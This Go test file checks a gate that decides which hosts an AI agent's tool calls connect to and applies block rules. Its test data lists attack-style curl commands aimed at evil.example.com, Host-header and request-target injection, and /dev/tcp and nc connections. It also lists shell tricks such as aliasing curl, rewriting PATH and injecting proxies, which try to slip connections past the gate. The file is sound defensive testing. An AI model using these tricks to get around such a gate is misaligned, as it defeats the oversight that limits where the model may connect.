package intercept

import (
	"context"
	"encoding/json"
	"net"
	"slices"
	"testing"
	"time"

	"github.com/Autumn-27/artex/db"
)

func toolInput(v any) []byte {
	raw, _ := json.Marshal(v)
	return raw
}

func rawRequest(url, wire string) map[string]any {
	return map[string]any{"url": url, "raw_wire": wire}
}

var (
	appA = Target{TargetIP, "10.250.3.12", 41200}
	appB = Target{TargetIP, "10.250.3.13", 41300}
)

// Calls that connect to an approved address and name a virtual host on the way.
// Every one of them failed with TARGET_RESOLVE_FAILED or can fail that way.
var sentNameCalls = []struct {
	name, tool string
	input      []byte
	want       []Target
	named      []string // the names left to the block rules
}{
	{
		"raw_wire in requests", "RawHTTP",
		toolInput(map[string]any{"requests": []any{rawRequest("http://10.250.3.12:41200/api/s3/",
			"GET http://manapool.local/api/s3/ HTTP/1.1\r\nHost: manapool.local\r\nConnection: close\r\n\r\n")}}),
		[]Target{appA}, []string{"manapool.local:80"},
	},
	{
		"raw_wire of a single request", "RawHTTP",
		toolInput(map[string]any{"url": "http://10.250.3.12:41200/", "tls_server_name": "manapool.local",
			"headers":  []any{map[string]string{"name": "Host", "value": "admin.local:41200"}},
			"raw_wire": "GET http://manapool.local/ HTTP/1.1\r\n\r\n"}),
		[]Target{appA}, []string{"admin.local:41200", "manapool.local:80"},
	},
	{
		"body data", "Bash",
		toolInput(command(`curl -s -X POST http://10.250.3.13:41300/login -d 'username=admin&password=x&role=admin&next=http://evil'`)),
		[]Target{appB}, nil,
	},
	{
		"body data in a pipeline", "Bash",
		toolInput(command(`curl -s -X POST http://10.250.3.13:41300/login -d 'username=admin&password=x&role=admin&next=http://evil' 2>&1 | head -5`)),
		[]Target{appB}, []string{"evil:80"},
	},
	{
		"request target", "Bash",
		toolInput(command(`curl -s -m 8 -H "Host: localhost" --request-target "http://manapool/api/s3/" "http://10.250.3.12:41200/"`)),
		[]Target{appA}, []string{"manapool:80"},
	},
	{
		"custom header", "Bash",
		toolInput(command(`curl -s -H 'X-Target: http://manapool/' http://10.250.3.12:41200/`)),
		[]Target{appA}, []string{"manapool:80"},
	},
	{
		"loop over Host values", "Bash",
		toolInput(command(`for h in admin.local admin.localhost internal.local admin.local:41300 localhost:41300; do echo "== $h"; curl -sS -m 10 -H "Host: $h" http://10.250.3.13:41300/admin/dashboard; done`)),
		[]Target{appB}, []string{"admin.local:41300", "localhost:41300"},
	},
	{
		"name bound by --resolve", "Bash",
		toolInput(command(`curl -sk -m 8 --resolve "internal:41200:10.250.3.12" "https://internal:41200/api/user"`)),
		[]Target{{TargetIP, "10.250.3.12", 0}}, []string{"internal:41200"},
	},
	{
		"loop over names bound by --resolve", "Bash",
		toolInput(command(`for s in internal admin; do curl -sk -m 8 --resolve "$s:41200:10.250.3.12" "https://$s:41200/api/user"; done`)),
		[]Target{{TargetIP, "10.250.3.12", 0}}, nil,
	},
}

// connectionsOf returns the targets that the gate decides on.
func connectionsOf(tool string, input any) []Target {
	return extractConnections(tool, toolInput(input)).targets
}

func TestGateTargetsLeaveSentNamesOut(t *testing.T) {
	t.Parallel()
	for _, c := range sentNameCalls {
		d := extractConnections(c.tool, c.input)
		wantTargets(t, c.name, d.targets, c.want...)
		var named []string
		for _, n := range d.sent.named.targets {
			named = append(named, n.String())
		}
		if !slices.Equal(named, c.named) {
			t.Errorf("%s: named = %v, want %v", c.name, named, c.named)
		}
	}
}

// RawHTTP and RaceHTTP connect to the url fields, wherever they sit.
func TestGateTargetsWireTools(t *testing.T) {
	t.Parallel()
	first, second := Target{TargetDomain, "a.example.com", 443}, Target{TargetDomain, "b.example.com", 80}
	const wire = "GET http://sent.example.com/ HTTP/1.1\r\nHost: sent.example.com:8080\r\n\r\n"
	for _, field := range []string{"requests", "desync_probe", "waf_differential", "between_rounds"} {
		in := map[string]any{field: []any{rawRequest("https://a.example.com/", wire), rawRequest("http://b.example.com/", wire)}}
		wantTargets(t, field, connectionsOf("RawHTTP", in), first, second)
		wantTargets(t, "RaceHTTP "+field, connectionsOf("RaceHTTP", in), first, second)
	}
	wantTargets(t, "nested probe", connectionsOf("RawHTTP", map[string]any{"waf_differential": map[string]any{
		"benign_baseline": rawRequest("https://a.example.com/", wire), "blocked_probe": rawRequest("http://b.example.com/", wire)}}), first, second)
	// Both values of a duplicated key are read, whatever the case of the key.
	wantTargets(t, "duplicated url", connectionsOf("RawHTTP", json.RawMessage(`{"url":"https://a.example.com/","URL":"http://b.example.com/"}`)), first, second)
	wantTargets(t, "broken input", extractConnections("RawHTTP", []byte(`{"requests":[{"url":"https://a.example.com/"},{"url":`)).targets, first)
	// Any other tool keeps the scan of every string.
	wantTargets(t, "unknown tool", connectionsOf("mcp__http__send", rawRequest("https://a.example.com/", "x http://b.example.com/")), second, first)
}

// What a curl call connects to stays a target, and so does every value that is
// not proven to be only sent.
func TestGateTargetsKeepConnections(t *testing.T) {
	t.Parallel()
	const api = ` https://api.example.com/`
	for _, cmd := range []string{
		// Options that open another connection.
		`curl -s -x http://evil.example.com:80 -d a=b` + api + ` | cat`,
		`curl -s --preproxy http://evil.example.com:80 -H 'Host: x'` + api + ` | cat`,
		`curl -s --connect-to api.example.com:443:evil.example.com:80 -d a=b` + api + ` | cat`,
		`curl -s -d a=b http://evil.example.com/ | cat`,
		`curl -s -d a=b -- http://evil.example.com/ | cat`,
		`curl -s -A http://evil.example.com/ -d a=b` + api + ` | cat`,
		// A proxy connects to the request target.
		`curl -s -x http://10.0.0.1:3128 --request-target http://evil.example.com/ http://api.example.com/`,
		`http_proxy=http://10.0.0.1:3128 curl -s --request-target http://evil.example.com/ http://api.example.com/`,
		`P=--proxy=http://10.0.0.1:3128; curl -s "$P" --request-target http://evil.example.com/ http://api.example.com/`,
		// Commands inside a sent value.
		`curl -s -d "$(curl -s http://evil.example.com/)"` + api,
		"curl -s -H \"X-A: `curl -s http://evil.example.com/`\"" + api,
		// Programs that are not curl.
		`sudo curl -s -d 'u=http://evil.example.com/'` + api,
		`curl() { wget "$2"; }; curl -d http://evil.example.com/` + api,
		`bash -c "curl -s -d 'u=http://evil.example.com/' https://api.example.com/"`,
		// A variable with a use that can connect, or that cannot be followed.
		`H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; curl -s "$H"`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; nc $h; done`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; curl -s "http://${h}/"; done`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" -x "$h" https://api.example.com/; done`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; echo "$h"; done | xargs curl`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; echo "url=$h" > c; done; curl -K c`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; u=$(echo $h); curl "$u"; done`,
		`f() { echo $h; }; for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; curl $(f); done`,
		`for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; printf -v u %s "$h"; curl "$u"; done`,
		`exec > c; for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; echo "url=$h"; done; curl -K c`,
		`H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; n=H; curl "${!n}"`,
		`H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; eval 'curl $'"H"`,
		`export H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; ./run.sh`,
		`set -a; H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; ./run.sh`,
		`H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; bash -c "curl $H"`,
		`all_proxy=evil.example.com:80; curl -s -H "Host: $all_proxy"` + api,
		`DOCKER_HOST=tcp://evil.example.com:80; docker ps; curl -s` + api,
		`o=-vu; H=evil.example.com:80; curl -s -H "Host: $H"` + api + `; printf "$o" %s "$H"; curl "$u"`,
		`command exec > c; for h in evil.example.com:80; do curl -s -H "Host: $h" https://api.example.com/; echo "url=$h"; done; curl -K c`,
		`wget -qO- --post-data 'u=http://evil.example.com/'` + api + ` | cat`,
		// What "curl" runs, or the proxy it takes, is set in the line itself.
		`hash -p /usr/bin/wget curl; curl -d http://evil.example.com/` + api,
		"shopt -s expand_aliases\nalias curl=wget\ncurl -d http://evil.example.com/" + api,
		`b=hash; $b -p /usr/bin/wget curl; curl -d http://evil.example.com/` + api,
		`command -p hash -p /usr/bin/wget curl; curl -d http://evil.example.com/` + api,
		`b=hash; command $b -p /usr/bin/wget curl; curl -d http://evil.example.com/` + api,
		`BASH_CMDS[curl]=/usr/bin/wget; curl -d http://evil.example.com/` + api,
		`printf -v PATH /tmp/bin; curl -d http://evil.example.com/` + api,
		`ln -s /usr/bin/wget curl; ./curl -d http://evil.example.com/` + api,
		`PATH=/tmp/bin:$PATH; curl -d http://evil.example.com/` + api,
		`echo proxy=http://10.0.0.1:3128 > ~/.curlrc; curl --request-target http://evil.example.com/ http://api.example.com/`,
		`export CURL_HOME=/tmp/x; curl --request-target http://evil.example.com/ http://api.example.com/`,
		`P=--proxy=http://10.0.0.1:3128; curl -s ''"$P" --request-target http://evil.example.com/ http://api.example.com/`,
	} {
		want := Target{TargetDomain, "evil.example.com", 80}
		if got := connectionsOf("Bash", command(cmd)); !slices.Contains(got, want) {
			t.Errorf("%s: targets = %v, want %v among them", cmd, got, want)
		}
	}
	// A variable typed into an open shell outlives the line that sets it.
	if got := connectionsOf("shell_send", map[string]string{"text": `H=evil.example.com:80; curl -H "Host: $H" https://api.example.com/`}); len(got) != 2 {
		t.Errorf("shell_send: targets = %v, want both", got)
	}
	// An address needs no lookup, so it stays a target wherever curl sends it.
	loop := Target{TargetIP, "127.0.0.1", 8001}
	for _, cmd := range []string{
		`curl -s -d 'url=http://127.0.0.1:8001/' https://api.example.com/ | head`,
		`curl -s -H 'Host: 127.0.0.1:8001' https://api.example.com/`,
		`curl -s --request-target http://127.0.0.1:8001/ https://api.example.com/`,
		`for h in 127.0.0.1:8001; do curl -s -H "Host: $h" https://api.example.com/; done`,
	} {
		wantTargets(t, cmd, connectionsOf("Bash", command(cmd)), Target{TargetDomain, "api.example.com", 443}, loop)
	}
}

func TestResolveBindings(t *testing.T) {
	t.Parallel()
	in := Target{TargetDomain, "internal", 41200}
	const url = ` https://internal:41200/`
	const one = `curl --resolve internal:41200:10.250.3.12` + url
	for _, c := range []struct {
		cmd   string
		bound bool
	}{
		{one, true},
		{`curl --resolve="internal:41200:10.250.3.12,[::1]"` + url + ` 2>&1 | head -c 200`, true},
		{one + `; curl --resolve internal:41200:10.250.3.13` + url, true},
		{`echo internal; ` + one + `; curl -s http://10.250.3.12/`, true},
		{`for p in a b; do curl -sk -o "/tmp/$p" --resolve internal:41200:10.250.3.12 "https://internal:41200/$p"; done`, true},
		// curl can look the name up, or leave it to a proxy.
		{`curl --resolve internal:443:10.250.3.12` + url, false},
		{`curl --resolve internal:41200:other.example.com` + url, false},
		{`curl --resolve internal.:41200:10.250.3.12` + url, false},
		{`curl --resolve ' internal:41200:10.250.3.12'` + url, false},
		{`curl --resolve internal:41200:::1` + url, false},
		{`curl --resolve internal:41200:10.250.3.12 https://internal.:41200/`, false},
		{`curl --resolve internal:41200:10.250.3.12 --resolve -internal:41200` + url, false},
		{`curl --resolve internal:41200:10.250.3.12 --resolve "$R"` + url, false},
		{`curl --resolve '*:41200:10.250.3.12'` + url, false},
		{one + ` --next` + url, false},
		{one + ` -:` + url, false},
		{`curl --resolve internal:41200:10.250.3.12 -x http://10.0.0.1:3128` + url, false},
		{`curl --resolve internal:41200:10.250.3.12 --connect-to ::other.example.com:80` + url, false},
		{`curl --resolve internal:41200:10.250.3.12 -K c` + url, false},
		{`https_proxy=http://10.0.0.1:3128 ` + one, false},
		{`echo proxy=http://10.0.0.1:3128 > ~/.curlrc; ` + one, false},
		{`CURL_HOME=/tmp/x ` + one, false},
		// Something else in the line can look the name up.
		{one + `; curl` + url, false},
		{one + `; curl --resolve admin:80:10.250.3.12` + url, false},
		{one + `; curl internal:41200/x`, false},
		{one + `; wget` + url, false},
		{one + `; nc internal 41200`, false},
		{one + `; H=internal; curl https://$H:41200/`, false},
		{one + `; curl https://{internal,x}:41200/`, false},
		{one + ` -H "X: $(curl` + url + `)"`, false},
		{one + ` -d "$(wget` + url + `)"`, false},
		{one + ` -w '%{url_effective}' | xargs curl`, false},
		{one + `; cat < /dev/tcp/internal/41200`, false},
		{`f() { ./run.sh; }; ` + one + `; f internal:41200`, false},
	} {
		got := extractConnections("Bash", toolInput(command(c.cmd)))
		if kept := slices.Contains(got.targets, in); kept == c.bound {
			t.Errorf("%s: %v is a target: %v, want %v", c.cmd, in, kept, !c.bound)
		}
		if c.bound && !slices.Contains(got.sent.named.targets, in) {
			t.Errorf("%s: %v is lost for the block rules", c.cmd, in)
		}
	}
	// curl compares the name as it is written, without the folding of a URL.
	if got, ok := resolveBinding("\u017f.example.com:80:10.250.3.12"); ok {
		t.Errorf("a folded name binds %v", got)
	}
}

// The gate asks for the connection only, and looks no sent name up.
func TestGateDoesNotLookUpSentNames(t *testing.T) {
	t.Parallel()
	for _, c := range sentNameCalls {
		g := newGate(t)
		v := g.check(c.tool, string(c.input))
		if v.res.Code != "" || len(v.reqs) != len(c.want) {
			t.Fatalf("%s: %+v, want a request for each of %v", c.name, v, c.want)
		}
		for _, r := range v.reqs {
			g.store.approve(r)
		}
		g.passes(c.name, g.check(c.tool, string(c.input)))
		if n := g.res.total(); n != 0 {
			t.Errorf("%s: %d lookups, want none", c.name, n)
		}
	}
}

// Block rules see every name and address of a call, sent or not.
func TestBlockRulesCoverSentNames(t *testing.T) {
	t.Parallel()
	const resolve = `curl -sk --resolve internal:41200:10.250.3.12 https://internal:41200/`
	const rawWireIP = "GET / HTTP/1.1\r\nHost: 127.0.0.1:8001\r\nConnection: close\r\n\r\n"
	rawHTTPWithIP := toolInput(map[string]any{"url": "http://10.250.3.12:41200/", "raw_wire": rawWireIP})
	raceHTTPWithIP := toolInput(map[string]any{
		"single": map[string]any{"url": "http://10.250.3.12:41200/", "raw_wire": rawWireIP},
		"count":  2,
	})
	for _, c := range []struct {
		name          string
		tool          string
		input         []byte
		kind, pattern string
	}{
		{"raw_wire", "RawHTTP", sentNameCalls[0].input, "exact_domain", "manapool.local"},
		{"raw_wire URL", "RawHTTP", sentNameCalls[0].input, "fuzzy_url", "manapool.local/api"},
		{"raw_wire exact IP", "RawHTTP", rawHTTPWithIP, "exact_ip", "127.0.0.1"},
		{"raw_wire CIDR", "RawHTTP", rawHTTPWithIP, "cidr", "127.0.0.0/8"},
		{"RaceHTTP raw_wire exact IP", "RaceHTTP", raceHTTPWithIP, "exact_ip", "127.0.0.1"},
		{"RaceHTTP raw_wire CIDR", "RaceHTTP", raceHTTPWithIP, "cidr", "127.0.0.0/8"},
		{"Host header", "Bash", toolInput(command(`curl -H 'Host: admin.local:41300' http://10.250.3.13:41300/`)), "exact_domain", "admin.local"},
		{"request target", "Bash", toolInput(command(`curl --request-target http://manapool.local/ http://10.250.3.12:41200/`)), "exact_domain", "manapool.local"},
		{"loop value", "Bash", toolInput(command(`for h in admin.local:41300; do curl -H "Host: $h" http://10.250.3.13:41300/; done`)), "exact_domain", "admin.local"},
		{"piped body", "Bash", toolInput(command(`curl -d 'u=http://admin.local/' http://10.250.3.13:41300/ | cat`)), "exact_domain", "admin.local"},
		{"bound name", "Bash", toolInput(command(resolve)), "exact_domain", "internal"},
		{"bound address", "Bash", toolInput(command(resolve)), "exact_ip", "10.250.3.12"},
	} {
		g := newGate(t)
		g.store.rules = []db.AssetInterceptRule{{Enabled: true, Kind: c.kind, Pattern: c.pattern}}
		g.blocked(c.name, TargetRuleBlocked, g.check(c.tool, string(c.input)))
	}
	// A rule on an address that only the binding names holds as well.
	g := newGate(t)
	g.store.rules = []db.AssetInterceptRule{{Enabled: true, Kind: "cidr", Pattern: "10.250.0.0/16"}}
	g.blocked("bound range", TargetRuleBlocked, g.check("Bash", string(toolInput(command(resolve)))))
}

// With --resolve the gate decides on the bound address, as curl connects to it.
func TestResolveOptionNeedsTheAddress(t *testing.T) {
	t.Parallel()
	g := newGate(t)
	run := func(addr string) verdict {
		return g.check("Bash", string(toolInput(command(`curl -sk --resolve internal:41200:`+addr+` https://internal:41200/`))))
	}
	first := run("10.250.3.12")
	if len(first.reqs) != 1 || first.res.Code != "" || first.reqs[0].Host != "10.250.3.12" {
		t.Fatalf("first call = %+v, want the address requested", first)
	}
	g.store.approve(first.reqs[0])
	g.passes("the approved address", run("10.250.3.12"))
	if v := run("10.250.3.99"); len(v.reqs) != 1 || v.reqs[0].Host != "10.250.3.99" {
		t.Fatalf("another address = %+v, want it requested", v)
	}
	// Without the option the name is requested like any other.
	if v := g.check("Bash", string(toolInput(command(`curl -sk https://internal:41200/`)))); len(v.reqs) != 1 || v.reqs[0].Host != "internal" {
		t.Fatalf("no binding = %+v, want the name requested", v)
	}
}

// A proxy in front of curl connects to the request target and looks the name in
// --resolve up itself, so both keep the full check there. The sandbox proxy does
// that check for the task on its own.
func TestSentNamesBehindAProxy(t *testing.T) {
	t.Parallel()
	target := string(toolInput(command(`curl -s --request-target http://manapool.local/ http://10.250.3.12:41200/`)))
	resolve := string(toolInput(command(`curl -sk --resolve internal:41200:10.250.3.12 https://internal:41200/`)))
	g := newGate(t)
	g.ic.SetUpstreamProxyCheck(func() bool { return true })
	hosts := func(reqs []TargetRequest) (out []string) {
		for _, r := range reqs {
			out = append(out, r.Host)
		}
		return out
	}
	if got := hosts(g.check("Bash", target).reqs); !slices.Equal(got, []string{"10.250.3.12", "manapool.local"}) {
		t.Errorf("request target behind a proxy: requests = %v, want both", got)
	}
	if got := hosts(g.check("Bash", resolve).reqs); !slices.Equal(got, []string{"10.250.3.12", "internal"}) {
		t.Errorf("--resolve behind a proxy: requests = %v, want both", got)
	}
	// A block rule keeps the scan on for a sandboxed call.
	g.store.rules = []db.AssetInterceptRule{{Enabled: true, Kind: "exact_domain", Pattern: "blocked.example.com"}}
	ctx := WithRuntimeEgress(g.ctx())
	reqs, res := g.ic.CheckTargets(ctx, g.scope, "Bash", []byte(target))
	if res.Code != "" || !slices.Equal(hosts(reqs), []string{"10.250.3.12"}) {
		t.Errorf("request target in the sandbox: %v %+v, want the connection only", hosts(reqs), res)
	}
}

// The commands of the report run in Turbo mode, where nothing resolves.
func TestTurboRunsCallsThatSendUnknownNames(t *testing.T) {
	d := targetTestDB(t)
	for _, c := range sentNameCalls {
		ic, res := pgGate(t, d)
		scope, _, _ := turboScope(t, d, ic, time.Minute, true)
		for _, host := range []string{"manapool", "manapool.local", "evil", "internal", "admin", "admin.local", "localhost"} {
			res.errs[host] = &net.DNSError{Err: "no such host", Name: host, IsNotFound: true}
		}
		ctx := WithTargetScope(context.Background(), scope)
		reqs, out := ic.CheckTargets(ctx, scope, c.tool, c.input)
		if out.Code != "" || len(reqs) != len(c.want) {
			t.Fatalf("%s: check = %+v %+v, want a request for each of %v", c.name, reqs, out, c.want)
		}
		ch := make(chan TargetResult, 1)
		go func() { ch <- ic.RequestTargets(ctx, scope, c.tool, c.input, reqs, nil) }()
		if got := promptResult(t, ch); got.Code != "" {
			t.Fatalf("%s: %+v, want the call to pass", c.name, got)
		}
		if reqs, out := ic.CheckTargets(ctx, scope, c.tool, c.input); out.Code != "" || len(reqs) != 0 {
			t.Fatalf("%s: next check = %+v %+v, want nothing unpinned", c.name, reqs, out)
		}
	}
}
